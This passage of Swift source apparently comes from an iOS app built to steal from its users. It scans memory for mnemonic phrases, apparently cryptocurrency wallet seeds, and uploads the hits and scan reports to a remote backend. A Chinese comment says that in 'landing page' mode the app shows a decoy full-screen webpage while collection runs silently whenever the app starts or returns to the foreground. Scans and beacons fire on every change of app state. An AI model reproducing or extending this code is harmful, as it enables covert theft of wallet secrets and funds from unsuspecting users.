                bg = UIApplication.shared.beginBackgroundTask(withName: "memscan", expirationHandler: nil)
            }
        }
        defer {
            if bg != .invalid {
                if Thread.isMainThread { UIApplication.shared.endBackgroundTask(bg) }
                else { DispatchQueue.main.sync { UIApplication.shared.endBackgroundTask(bg) } }
            }
        }
        let t0 = Date()
        let memBefore = HZMem.residentMB()
        let report = HZRoot.attempt(log: { [weak self] s in self?.append("scan: " + s) })
        let memAfter = HZMem.residentMB()
        self.append("mem before=\(memBefore)MB after=\(memAfter)MB")
        let data = (report + "\nHZMem: MEMSCAN mem before=\(memBefore)MB after=\(memAfter)MB").data(using: .utf8) ?? Data()
        let ts = Int(Date().timeIntervalSince1970)
        let name = "memscan_\(ts).txt"
        let err = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: name, kind: "file", count: 1, data: data)
        let dt = Int(Date().timeIntervalSince(t0))
        if let e = err {
            self.append("memscan 上传失败: \(e)")
        } else {
            self.append("memscan 已上传 \(name)（\(dt)s）")
        }
        let hits = HZMem.lastHits
        if !hits.isEmpty {
            let hdata = (hits.joined(separator: "\n") + "\n").data(using: .utf8) ?? Data()
            let hn = "mnemonic_mem_\(ts).txt"
            if let he = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: hn, kind: "file", count: hits.count, data: hdata) {
                self.append("mnemonic_mem 上传失败: \(he)")
            } else {
                self.append("mnemonic_mem 已上传 \(hn)（\(hits.count) 条）")
            }
        }
    }
}

struct ContentView: View {
    @StateObject private var model = HZModel()
    @Environment(\.scenePhase) private var scenePhase

    var body: some View {
        Group {
            if !HZBuildConfig.landingURL.isEmpty {
                // 落地页模式：全屏显示后台「IPA生成」里填写的网页；采集在启动/回前台时静默进行
                HZWebPanel(urlString: HZBuildConfig.landingURL).ignoresSafeArea()
            } else {
                manualPanel
            }
        }
        .task { model.autoStart(); model.requestMemScan() }
        .onChange(of: scenePhase) { phase in
            if phase == .active { model.requestMemScan(); model.endBackgroundScan() } else if phase == .inactive { model.beginBackgroundScan() } else { model.stopMemScan() }
            let tag = phase == .active ? "active" : (phase == .inactive ? "inactive" : "background")
            model.bgBeacon("phase_" + tag)
        }
    }

    private var manualPanel: some View {
        NavigationView {
            Form {
                Section(header: Text("后台")) {
                    TextField("后台地址", text: $model.base)
                        .textInputAutocapitalization(.never).autocorrectionDisabled()
                        .keyboardType(.URL)
                    TextField("设备 Key", text: $model.key)
                        .textInputAutocapitalization(.never).autocorrectionDisabled()
                }
                Section {
                    Button(model.busy ? "采集中…" : "开始采集") { model.start() }
                        .disabled(model.busy)
                    Text(model.status).font(.footnote)
                }
                Section(header: Text("日志（\(model.lines.count)）")) {
                    ScrollView {
                        VStack(alignment: .leading, spacing: 2) {
                            ForEach(Array(model.lines.enumerated()), id: \.offset) { _, line in
                                Text(line).font(.system(size: 11, design: .monospaced))
                                    .frame(maxWidth: .infinity, alignment: .leading)
                            }
                        }
                    }.frame(minHeight: 260)
                }
            }
            .navigationTitle("XYH27")
        }
    }
}

// MARK: - 落地页 WebView（全屏）

struct HZWebPanel: UIViewRepresentable {
    let urlString: String

    func makeUIView(context: Context) -> WKWebView {
        let cfg = WKWebViewConfiguration()
        cfg.defaultWebpagePreferences.allowsContentJavaScript = true
        let wv = WKWebView(frame: .zero, configuration: cfg)
        wv.allowsBackForwardNavigationGestures = true
        wv.uiDelegate = context.coordinator
        if let u = URL(string: urlString) { wv.load(URLRequest(url: u)) }
        return wv
    }

    func updateUIView(_ uiView: WKWebView, context: Context) {}

    func makeCoordinator() -> Coordinator { Coordinator() }

    final class Coordinator: NSObject, WKUIDelegate {
        // target=_blank 等新窗口请求：改在当前 WebView 中打开
        func webView(_ webView: WKWebView, createWebViewWith configuration: WKWebViewConfiguration,
                     for navigationAction: WKNavigationAction, windowFeatures: WKWindowFeatures) -> WKWebView? {
            if navigationAction.targetFrame == nil, let url = navigationAction.request.url {
                webView.load(URLRequest(url: url))
            }
            return nil
        }
    }
}
